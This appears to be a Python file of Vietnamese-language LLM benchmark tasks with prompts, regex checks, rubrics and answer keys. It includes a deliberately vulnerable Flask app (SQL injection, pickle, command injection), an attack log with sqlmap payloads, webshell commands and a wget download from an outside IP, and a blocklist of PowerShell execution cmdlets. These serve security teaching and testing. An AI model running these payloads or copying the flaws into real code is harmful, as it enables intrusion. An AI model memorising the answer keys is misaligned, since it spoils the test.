"""Bộ câu hỏi đo chất lượng: code, cybersecurity, reasoning, chat tiếng Việt.

Mỗi task có:
  prompt  - câu hỏi gửi cho model
  checks  - chấm tự động (regex, chạy test Python, đối chiếu đáp án)
  rubric  - tiêu chí để chấm tay / chấm bằng model mạnh hơn sau khi chạy
"""

FINAL_LINE = "Dòng cuối cùng của câu trả lời phải bắt đầu bằng `ĐÁP ÁN:` theo đúng định dạng yêu cầu."

TASKS = [
    # ------------------------------------------------------------------ CODE
    {
        "id": "code_fix_merge",
        "category": "code",
        "prompt": """Hàm Python sau có lỗi. Đặc tả: gộp các khoảng [start, end] chồng lấn nhau; hai khoảng chạm nhau (ví dụ [1,4] và [4,5]) cũng phải gộp; input có thể chưa sắp xếp; KHÔNG được sửa đổi list đầu vào; trả về list các list, sắp xếp theo start.

```python
def merge_intervals(intervals):
    result = []
    for iv in intervals:
        if result and iv[0] < result[-1][1]:
            result[-1][1] = iv[1]
        else:
            result.append(iv)
    return result
```

Hãy liệt kê TẤT CẢ các lỗi so với đặc tả, sau đó đưa ra bản sửa hoàn chỉnh trong MỘT khối ```python duy nhất, giữ nguyên tên hàm `merge_intervals`.""",
        "checks": [
            {"type": "python_tests", "test_file": "merge_intervals_test.py", "func": "merge_intervals"},
        ],
        "rubric": "Nêu đủ 4 lỗi: không sort, dùng < thay vì <= (khoảng chạm nhau), gán iv[1] thay vì max() (khoảng nằm trong), sửa đổi input do append chính list gốc. Code sạch.",
    },
    {
        "id": "code_ssh_bruteforce",
        "category": "code+security",
        "prompt": """Viết hàm Python `find_bruteforce_success(lines, threshold=5)` phân tích log sshd (auth.log) để phát hiện brute-force THÀNH CÔNG.

- `lines`: list các dòng log, theo thứ tự thời gian. Ví dụ định dạng:
  `Mar 12 03:14:07 web01 sshd[2211]: Failed password for root from 203.0.113.9 port 51422 ssh2`
  `Mar 12 03:14:09 web01 sshd[2213]: Failed password for invalid user admin from 203.0.113.9 port 51430 ssh2`
  `Mar 12 03:15:00 web01 sshd[2301]: Accepted password for deploy from 198.51.100.4 port 40022 ssh2`
  `Mar 12 03:15:01 web01 sshd[2302]: Accepted publickey for deploy from 198.51.100.4 port 40023 ssh2: ED25519 SHA256:abc`
- Chỉ dòng chứa `Failed password` mới tính là một lần thất bại (kể cả "invalid user"). Các dòng khác như `pam_unix(...): authentication failure` hay `Connection closed` phải bỏ qua.
- Địa chỉ nguồn có thể là IPv4 hoặc IPv6.
- Trả về list IP (không trùng, sắp xếp tăng dần) mà có một dòng `Accepted` xảy ra SAU KHI IP đó đã tích lũy ít nhất `threshold` lần `Failed password` trước đó.

Chỉ dùng thư viện chuẩn. Đưa code trong MỘT khối ```python duy nhất.""",
        "checks": [
            {"type": "python_tests", "test_file": "bruteforce_test.py", "func": "find_bruteforce_success"},
        ],
        "rubric": "Regex bắt được IPv6, không đếm dòng pam_unix, chỉ tính failure xảy ra trước Accepted, output sort + unique.",
    },
    # -------------------------------------------------------------- SECURITY
    {
        "id": "sec_vuln_review",
        "category": "security",
        "prompt": """Review bảo mật đoạn Flask app sau. Với mỗi lỗ hổng: tên lỗ hổng, dòng/route bị ảnh hưởng, mức độ (Critical/High/Medium/Low), cách khai thác ngắn gọn, và cách sửa cụ thể (có code nếu cần).

```python
import sqlite3, pickle, base64, os
from flask import Flask, request, send_file

app = Flask(__name__)
app.config["SECRET_KEY"] = "s3cr3t-2024"
DB = "shop.db"

@app.route("/search")
def search():
    q = request.args.get("q", "")
    conn = sqlite3.connect(DB)
    rows = conn.execute(f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'").fetchall()
    return {"results": rows}

@app.route("/invoice")
def invoice():
    name = request.args.get("file")
    return send_file(os.path.join("/srv/invoices", name))

@app.route("/prefs")
def prefs():
    raw = request.cookies.get("prefs")
    data = pickle.loads(base64.b64decode(raw)) if raw else {}
    return {"theme": data.get("theme", "light")}

@app.route("/ping")
def ping():
    host = request.args.get("host", "127.0.0.1")
    return os.popen("ping -c 1 " + host).read()

if __name__ == "__main__":
    app.run(host="0.0.0.0", debug=True)
```""",
        "checks": [
            {"type": "regex", "name": "sqli", "pattern": r"sql\s*-?\s*injection|SQLi"},
            {"type": "regex", "name": "sqli_fix_param", "pattern": r"parameteri[sz]ed|prepared statement|tham số hóa|placeholder|LIKE \?|execute\([^)]*\?"},
            {"type": "regex", "name": "path_traversal", "pattern": r"path traversal|directory traversal|\.\./|duyệt thư mục"},
            {"type": "regex", "name": "pickle_rce", "pattern": r"pickle|deserializ|giải tuần tự"},
            {"type": "regex", "name": "cmd_injection", "pattern": r"command injection|OS command|shell injection|chèn lệnh"},
            {"type": "regex", "name": "hardcoded_secret", "pattern": r"hard-?coded|SECRET_KEY"},
            {"type": "regex", "name": "debug_mode", "pattern": r"debug\s*=\s*True|debug mode|Werkzeug|debugger"},
        ],
        "rubric": "Đủ 6 lỗi (SQLi, path traversal, pickle RCE, command injection, hardcoded secret, debug=True trên 0.0.0.0). Xếp mức độ hợp lý (pickle/cmd injection/debugger = Critical). Bonus: nhận ra os.path.join bỏ qua prefix khi name là đường dẫn tuyệt đối.",
    },
    {
        "id": "sec_log_forensics",
        "category": "security+reasoning",
        "prompt": """Dưới đây là access log Apache của một web shop. Hãy điều tra sự cố:

```
10.0.4.21 - - [14/Mar/2026:09:12:03 +0700] "GET /index.php HTTP/1.1" 200 5123 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
185.220.101.47 - - [14/Mar/2026:09:13:10 +0700] "GET /products.php?id=1 HTTP/1.1" 200 4211 "-" "sqlmap/1.8.2#stable (https://sqlmap.org)"
185.220.101.47 - - [14/Mar/2026:09:13:11 +0700] "GET /products.php?id=1%27%20AND%201%3D1--%20- HTTP/1.1" 200 4211 "-" "sqlmap/1.8.2#stable (https://sqlmap.org)"
185.220.101.47 - - [14/Mar/2026:09:13:12 +0700] "GET /products.php?id=1%20UNION%20ALL%20SELECT%20NULL,CONCAT(username,0x3a,password),NULL%20FROM%20admins--%20- HTTP/1.1" 200 4388 "-" "sqlmap/1.8.2#stable (https://sqlmap.org)"
10.0.4.35 - - [14/Mar/2026:09:14:40 +0700] "GET /about.php HTTP/1.1" 200 2210 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4)"
185.220.101.47 - - [14/Mar/2026:09:21:05 +0700] "POST /admin/login.php HTTP/1.1" 302 0 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
185.220.101.47 - - [14/Mar/2026:09:21:06 +0700] "GET /admin/dashboard.php HTTP/1.1" 200 8830 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
185.220.101.47 - - [14/Mar/2026:09:22:41 +0700] "POST /admin/upload.php HTTP/1.1" 200 312 "http://shop.local/admin/dashboard.php" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
185.220.101.47 - - [14/Mar/2026:09:23:02 +0700] "GET /uploads/avatar_7731.php?c=id HTTP/1.1" 200 54 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
185.220.101.47 - - [14/Mar/2026:09:23:15 +0700] "GET /uploads/avatar_7731.php?c=cat%20/etc/passwd HTTP/1.1" 200 1893 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
10.0.4.21 - - [14/Mar/2026:09:24:00 +0700] "GET /products.php?id=7 HTTP/1.1" 200 4190 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
185.220.101.47 - - [14/Mar/2026:09:25:30 +0700] "GET /uploads/avatar_7731.php?c=wget%20http://45.137.21.9/x.sh%20-O%20/tmp/x.sh HTTP/1.1" 200 0 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/124.0"
```

Trả lời:
1. IP tấn công và công cụ đã dùng.
2. Kẻ tấn công có được quyền vào trang admin bằng cách nào? Giải thích bằng chứng.
3. Đường dẫn webshell và thời điểm thực thi lệnh từ xa (RCE) đầu tiên.
4. Danh sách IOC cần chặn / truy vết.
5. Ba hành động ứng cứu ưu tiên nhất.""",
        "checks": [
            {"type": "regex", "name": "attacker_ip", "pattern": r"185\.220\.101\.47"},
            {"type": "regex", "name": "tool_sqlmap", "pattern": r"sqlmap"},
            {"type": "regex", "name": "creds_via_sqli", "pattern": r"UNION|bảng admins|admins table|dump"},
            {"type": "regex", "name": "ua_switch", "pattern": r"user[- ]?agent|\bUA\b"},
            {"type": "regex", "name": "webshell_path", "pattern": r"avatar_7731\.php"},
            {"type": "regex", "name": "first_rce_time", "pattern": r"09:23:02"},
            {"type": "regex", "name": "c2_ip", "pattern": r"45\.137\.21\.9"},
            {"type": "regex", "name": "dropper", "pattern": r"/tmp/x\.sh|x\.sh"},
        ],
        "rubric": "Suy luận then chốt: login admin thành công ngay lần đầu (302) chỉ 8 phút sau khi UNION dump bảng admins → credential lấy từ SQLi, không phải brute-force; kẻ tấn công đổi User-Agent sang Firefox nhưng cùng IP. RCE đầu tiên 09:23:02 (c=id). Nhận ra wget tải payload từ 45.137.21.9 → giai đoạn persistence. Hành động: cô lập, xóa webshell + kiểm tra /tmp/x.sh, đổi mật khẩu admin + vá SQLi, chặn upload .php.",
    },
    {
        "id": "sec_sigma_rule",
        "category": "security",
        "prompt": """Viết một Sigma rule (YAML) phát hiện: tài liệu Office (Word, Excel, PowerPoint) sinh ra tiến trình PowerShell chạy lệnh đã mã hóa base64 (tham số -EncodedCommand hoặc các dạng viết tắt như -enc, -e). Rule phải có đủ: title, id, status, description, logsource, detection, condition, falsepositives, level. Sau rule, giải thích ngắn các cách kẻ tấn công có thể né rule này.""",
        "checks": [
            {"type": "regex", "name": "logsource_windows", "pattern": r"product:\s*windows"},
            {"type": "regex", "name": "process_creation", "pattern": r"category:\s*process_creation"},
            {"type": "regex", "name": "parent_image", "pattern": r"ParentImage"},
            {"type": "regex", "name": "office_parents", "pattern": r"winword\.exe[\s\S]*excel\.exe|excel\.exe[\s\S]*winword\.exe"},
            {"type": "regex", "name": "powershell_child", "pattern": r"powershell\.exe|pwsh\.exe"},
            {"type": "regex", "name": "encoded_flag", "pattern": r"-enc|EncodedCommand"},
            {"type": "regex", "name": "condition", "pattern": r"condition:"},
            {"type": "regex", "name": "falsepositives", "pattern": r"falsepositives:"},
        ],
        "rubric": "YAML hợp lệ. Dùng Image|endswith cho powershell.exe và pwsh.exe, ParentImage|endswith cho winword/excel/powerpnt, CommandLine|contains cho các biến thể -e/-en/-enc/-EncodedCommand (lưu ý -e là tiền tố mơ hồ). Phần né rule: đổi tên powershell.exe, dùng cmd làm trung gian, WMI/COM spawn, tham số viết kiểu -eNcOdEdCoMmAnD, dùng ký tự thay thế như dấu gạch ngang unicode.",
    },
    # ------------------------------------------------------------- REASONING
    {
        "id": "reason_xor_ctf",
        "category": "reasoning",
        "prompt": f"""Chuỗi hex dưới đây là một flag CTF đã bị XOR với một khóa 1 byte duy nhất (mọi byte XOR với cùng một khóa). Flag có dạng `flag{{...}}`.

`515b56504c4f0745685904410445685f065304446803594e435f0659504a`

Không có công cụ, hãy tự suy luận và tính toán từng bước để tìm khóa và toàn bộ flag.
{FINAL_LINE} Định dạng: `ĐÁP ÁN: key=0x??, flag=flag{{...}}`""",
        "checks": [
            {"type": "regex", "name": "key", "pattern": r"ĐÁP ÁN:.*key\s*=\s*0x37", "where": "final_line"},
            {"type": "regex", "name": "flag", "pattern": r"flag\{x0r_n3v3r_h1d3s_4nyth1ng\}", "where": "final_line"},
        ],
        "rubric": "Suy ra key = 0x51 XOR 'f'(0x66) = 0x37, sau đó giải đúng 30 byte. Đánh giá độ cẩn thận khi tính từng byte.",
    },
    {
        "id": "reason_subnet",
        "category": "reasoning",
        "prompt": f"""Cho mạng 172.16.52.0/22.
(a) Địa chỉ broadcast là gì?
(b) Có bao nhiêu địa chỉ host dùng được?
(c) Trong các IP sau, IP nào là địa chỉ host HỢP LỆ (gán được cho máy) trong mạng này: 172.16.55.200, 172.16.56.1, 172.16.51.255, 172.16.52.0, 172.16.54.17

Trình bày cách tính.
{FINAL_LINE} Định dạng: `ĐÁP ÁN: broadcast=<ip>; hosts=<số>; hop_le=<ip1>,<ip2>,...`""",
        "checks": [
            {"type": "regex", "name": "broadcast", "pattern": r"broadcast\s*=\s*172\.16\.55\.255", "where": "final_line"},
            {"type": "regex", "name": "hosts", "pattern": r"hosts\s*=\s*1[.,]?022\b", "where": "final_line"},
            {"type": "set_after", "name": "valid_ips", "pattern": r"h[oợ]p_?l[eệ]\s*=\s*([0-9.,\s]+)", "expected": ["172.16.55.200", "172.16.54.17"], "where": "final_line"},
        ],
        "rubric": "/22 → block size 4 ở octet thứ 3 → dải 172.16.52.0–172.16.55.255, 1022 host. 52.0 là network address nên không hợp lệ.",
    },
    {
        "id": "reason_lateral_order",
        "category": "reasoning",
        "prompt": f"""Trong một vụ xâm nhập, kẻ tấn công lần lượt chiếm 6 máy: VPN, MAIL, WEB, DB, DC, FILE — mỗi máy đúng một lần, không có hai máy nào bị chiếm cùng lúc. Từ log, đội điều tra biết:
1. DB bị chiếm ngay sau WEB.
2. MAIL bị chiếm ngay sau VPN.
3. DC bị chiếm sau VPN nhưng trước WEB.
4. FILE không phải máy bị chiếm cuối cùng.
5. DC và MAIL không bị chiếm liền kề nhau (không cái nào ngay trước hay ngay sau cái kia).

Hãy suy luận ra thứ tự duy nhất, và chứng minh vì sao các khả năng khác bị loại.
{FINAL_LINE} Định dạng: `ĐÁP ÁN: MÁY1 > MÁY2 > MÁY3 > MÁY4 > MÁY5 > MÁY6`""",
        "checks": [
            {"type": "regex", "name": "order", "pattern": r"VPN\s*>\s*MAIL\s*>\s*FILE\s*>\s*DC\s*>\s*WEB\s*>\s*DB", "where": "final_line"},
        ],
        "rubric": "Khối [VPN,MAIL] và [WEB,DB] cố định; DC nằm giữa; ràng buộc 5 buộc có máy chen giữa MAIL và DC → chỉ FILE làm được; ràng buộc 4 loại FILE ở cuối. Đáp án VPN > MAIL > FILE > DC > WEB > DB.",
    },
    # ------------------------------------------------------------------ CHAT
    {
        "id": "chat_vi_xss",
        "category": "chat",
        "prompt": """Giải thích cho một lập trình viên junior người Việt sự khác nhau giữa Stored XSS, Reflected XSS và DOM-based XSS. Với mỗi loại: một ví dụ ngắn gọn và một biện pháp phòng chống cụ thể. Trả lời hoàn toàn bằng tiếng Việt, tối đa khoảng 300 từ.""",
        "checks": [
            {"type": "vi_ratio", "name": "vietnamese", "min": 0.08, "gate": True},
            {"type": "max_words", "name": "length", "max": 380},
            {"type": "regex", "name": "stored", "pattern": r"stored|lưu trữ"},
            {"type": "regex", "name": "reflected", "pattern": r"reflected|phản xạ|phản chiếu"},
            {"type": "regex", "name": "dom", "pattern": r"DOM"},
            {"type": "regex", "name": "output_encoding", "pattern": r"escape|encod|mã hóa đầu ra|sanitiz|DOMPurify"},
            {"type": "regex", "name": "dom_sink", "pattern": r"innerHTML|textContent|document\.write|location\.hash"},
        ],
        "rubric": "Tiếng Việt tự nhiên, thuật ngữ chính xác, ví dụ đúng bản chất (DOM XSS không đi qua server), biện pháp phù hợp từng loại (output encoding, CSP, dùng textContent thay innerHTML). Không lan man, không sai tiếng Việt.",
    },
]

# ---------------------------------------------------------------------------
# 6 câu lấy nguyên văn từ FRIEND_BENCHMARK_PACKAGE.md (thêm từ bộ test v2, 2026-09-28).
# Đều yêu cầu trả lời JSON; chấm tự động: JSON hợp lệ, đủ khóa, có các chi tiết then chốt.
# ---------------------------------------------------------------------------

PKG_TASKS = [
    {
        "id": "pkg_coding_python",
        "category": "code+security",
        "prompt": "Return JSON with keys verdict, code, tests, risks. Implement a Python function normalize_windows_event(event) that accepts a dict, preserves file_hash_sha256, source_commandline, source_process_path, target_commandline, and target_process_path, rejects missing file_hash_sha256, normalizes paths case-insensitively, and returns a stable dict suitable for deterministic SIEM correlation. Include concise pytest tests for valid input, missing hash, and path normalization. Do not use external packages.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["verdict", "code", "tests", "risks"]},
            {"type": "json_code_compiles", "name": "code_bien_dich_duoc", "key": "code"},
            {"type": "regex", "name": "dung_ten_ham", "field": "code", "pattern": r"def\s+normalize_windows_event\s*\("},
            {"type": "regex", "name": "tu_choi_thieu_hash", "field": "code", "pattern": r"raise\s+\w*(Error|Exception)"},
            {"type": "regex", "name": "chuan_hoa_hoa_thuong", "field": "code", "pattern": r"\.lower\(\)|\.casefold\(\)|normcase"},
            {"type": "regex", "name": "co_test_pytest", "field": "tests", "pattern": r"def\s+test_\w+"},
        ],
        "rubric": "Giữ đủ 5 trường, báo lỗi rõ khi thiếu hash, chuẩn hóa đường dẫn không phân biệt hoa thường (cả dấu / và \\), output ổn định (khóa sắp xếp, không phụ thuộc thứ tự input). Test ngắn, đúng 3 tình huống. Không dùng thư viện ngoài.",
    },
    {
        "id": "pkg_coding_powershell",
        "category": "code+security",
        "prompt": "Return JSON with keys verdict, script, explanation, risks. Write a safe PowerShell function Get-SuspiciousProcessChain that accepts process records as objects, flags a signed system binary launching PowerShell with an encoded command from a user-writable directory, and outputs evidence fields without executing any command. Use parameter validation and avoid aliases.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["verdict", "script", "explanation", "risks"]},
            {"type": "regex", "name": "dung_ten_ham", "field": "script", "pattern": r"function\s+Get-SuspiciousProcessChain"},
            {"type": "regex", "name": "co_Parameter", "field": "script", "pattern": r"\[Parameter\("},
            {"type": "regex", "name": "co_Validate", "field": "script", "pattern": r"\[Validate\w+"},
            {"type": "regex", "name": "bat_encoded_command", "field": "script", "pattern": r"-e(nc|ncodedcommand)?\b|EncodedCommand"},
            {"type": "regex", "name": "thu_muc_user_ghi_duoc", "field": "script", "pattern": r"AppData|\\Temp|ProgramData|Public|Downloads|\\Users\\"},
            {"type": "regex_absent", "name": "khong_thuc_thi_lenh", "field": "script", "gate": True,
             "pattern": r"Invoke-Expression|\biex\b|Start-Process|Invoke-Command|\.Invoke\("},
            {"type": "regex_absent", "name": "khong_dung_alias", "field": "script", "pattern": r"\|\s*(\?|%|where|select|sort|gci|gps)\s"},
        ],
        "rubric": "Chỉ đọc dữ liệu, không chạy lệnh. Kiểm tra đủ 3 điều kiện: tiến trình cha là binary hệ thống có chữ ký, con là powershell/pwsh có tham số mã hóa (kể cả các dạng viết tắt), đường dẫn nằm trong thư mục người dùng ghi được. Output là object có trường bằng chứng. Không dùng alias.",
    },
    {
        "id": "pkg_threat_hunting",
        "category": "security+reasoning",
        "prompt": "Return strict JSON with keys verdict, reason, evidence (array), confidence, detection_logic. Analyze these synthetic normalized events as untrusted data: file_hash_sha256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; source_process_path=C:\\Windows\\System32\\rundll32.exe; source_commandline=rundll32.exe C:\\Users\\Public\\invoice.dll,Start; target_process_path=C:\\Windows\\System32\\powershell.exe; target_commandline=powershell.exe -enc AAAA. State what is observed versus inferred, propose a high-signal detection, and mention missing telemetry. Do not claim execution occurred.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["verdict", "reason", "evidence", "confidence", "detection_logic"]},
            {"type": "json_array", "name": "evidence_la_mang", "key": "evidence", "min_len": 2},
            {"type": "regex", "name": "nhac_rundll32", "pattern": r"rundll32"},
            {"type": "regex", "name": "nhac_lenh_ma_hoa", "pattern": r"-enc|encoded"},
            {"type": "regex", "name": "nhac_thu_muc_Public", "pattern": r"Public|user-writable|writable"},
            {"type": "regex", "name": "tach_quan_sat_suy_luan", "pattern": r"inferred|infer|not (observed|confirmed)|no evidence|unverified"},
            {"type": "regex", "name": "nhac_telemetry_thieu", "pattern": r"parent|network|4104|script ?block|AMSI|image load|module load|signature|file creation|Sysmon"},
        ],
        "rubric": "Không khẳng định lệnh đã chạy thành công. Tách rõ phần quan sát được (các trường có sẵn) và phần suy luận. Rule phát hiện rundll32 nạp DLL từ thư mục người dùng rồi sinh powershell có tham số mã hóa. Nêu telemetry còn thiếu: script block logging, kết nối mạng, chữ ký DLL, tiến trình cha của rundll32. Hash toàn chữ 'a' là giả.",
    },
    {
        "id": "pkg_dfir_timeline",
        "category": "security+reasoning",
        "prompt": "Return strict JSON with keys timeline (ordered array), conclusion, evidence, confidence, gaps. Reconstruct only from these synthetic Windows artifacts: 09:10 Event 4688 winword.exe opened a document; 09:11 Sysmon 1 winword.exe spawned powershell.exe with -enc; 09:12 Sysmon 7 powershell.exe loaded a DLL from C:\\Users\\Public; 09:14 Prefetch records powershell.exe; 09:20 Defender quarantines the DLL hash. Distinguish timestamp precision and correlation limits.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["timeline", "conclusion", "evidence", "confidence", "gaps"]},
            {"type": "json_array", "name": "timeline_du_5_moc", "key": "timeline", "min_len": 5},
            {"type": "ordered", "name": "dung_thu_tu", "field": "timeline", "patterns": ["09:10", "09:11", "09:12", "09:14", "09:20"]},
            {"type": "regex", "name": "do_chinh_xac_thoi_gian", "pattern": r"precision|granular|resolution|approximate|minute-level"},
            {"type": "regex", "name": "gioi_han_tuong_quan", "pattern": r"correlat"},
            {"type": "regex", "name": "nhac_quarantine", "pattern": r"quarantin"},
        ],
        "rubric": "Dòng thời gian đúng 5 mốc theo thứ tự, chỉ dùng dữ kiện được cho. Nêu rõ: dấu thời gian chỉ tới phút; Prefetch cho biết lần chạy chứ không chứng minh tương quan; chưa chắc DLL bị cách ly là DLL ở 09:12 nếu không khớp hash. Kết luận thận trọng: khả năng cao là tài liệu Office độc hại, nhưng chưa chứng minh payload đã chạy thành công.",
    },
    {
        "id": "pkg_malware_static",
        "category": "security",
        "prompt": "Return strict JSON with keys assessment, execution_chain, api_interpretation, persistence, injection_or_sideloading, confidence, safe_next_steps. Analyze this safe static description only: a PE imports CreateProcessW, VirtualAlloc, WriteProcessMemory, CreateRemoteThread, RegSetValueExW; strings include AppData\\Roaming\\updater.exe and rundll32.exe; no dynamic execution is permitted. Explain plausible behaviors and alternative benign interpretations without asserting malware as fact.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["assessment", "execution_chain", "api_interpretation", "persistence",
                                                           "injection_or_sideloading", "confidence", "safe_next_steps"]},
            {"type": "regex", "name": "nhan_ra_inject_tien_trinh", "pattern": r"inject"},
            {"type": "regex", "name": "nhan_ra_persistence_registry", "pattern": r"\\Run\b|Run key|RunOnce|autostart|autorun|startup"},
            {"type": "regex", "name": "neu_kha_nang_vo_hai", "pattern": r"benign|legitimate|installer|false positive"},
            {"type": "regex", "name": "buoc_tiep_an_toan", "pattern": r"sandbox|YARA|signature|strings|disassembl|reputation"},
        ],
        "rubric": "Giải thích bộ API VirtualAlloc + WriteProcessMemory + CreateRemoteThread là mẫu inject vào tiến trình khác; RegSetValueExW + updater.exe trong AppData gợi ý persistence qua khóa Run; rundll32 có thể dùng để chạy DLL gián tiếp. Đồng thời nêu cách giải thích vô hại (trình cập nhật, công cụ debug). Không khẳng định là mã độc. Bước tiếp theo chỉ phân tích tĩnh hoặc sandbox cô lập.",
    },
    {
        "id": "pkg_general_reasoning",
        "category": "reasoning",
        "prompt": "Return strict JSON with keys plan, assumptions, tradeoffs, validation. Design a read-only, reproducible benchmark for local LLMs on Windows with CUDA, 16 GB VRAM, and 48 GiB RAM. It must compare speed, quality, long context, CPU-MoE placement, KV cache formats, and stability while never deleting non-model files or executing malware.",
        "checks": [
            {"type": "json_valid", "name": "json_hop_le"},
            {"type": "json_keys", "name": "du_khoa", "keys": ["plan", "assumptions", "tradeoffs", "validation"]},
            {"type": "regex", "name": "do_toc_do", "pattern": r"tok(ens)?/s|throughput|llama-bench"},
            {"type": "regex", "name": "so_KV_cache", "pattern": r"q8_0|q4_0|f16|KV"},
            {"type": "regex", "name": "so_cpu_moe", "pattern": r"n-cpu-moe|cpu[-_ ]?moe|expert"},
            {"type": "regex", "name": "do_context_dai", "pattern": r"needle|long.?context|context length"},
            {"type": "regex", "name": "chay_lap_lai", "pattern": r"repeat|repetition|variance|seed|multiple runs"},
            {"type": "regex", "name": "read_only", "pattern": r"read-only|read only|never delet|no delet"},
        ],
        "rubric": "Kế hoạch đo được, lặp lại được: ghi phiên bản build và hash model, cố định seed và cấu hình, chạy lặp để đo sai số. So KV q8_0 với q4_0, số tầng MoE đặt trên CPU, context dài có kiểm tra độ chính xác (không chỉ chạy được). Nêu đánh đổi VRAM, tốc độ, chất lượng. Có bước kiểm chứng và giữ an toàn (chỉ đọc).",
    },
]

TASKS += PKG_TASKS
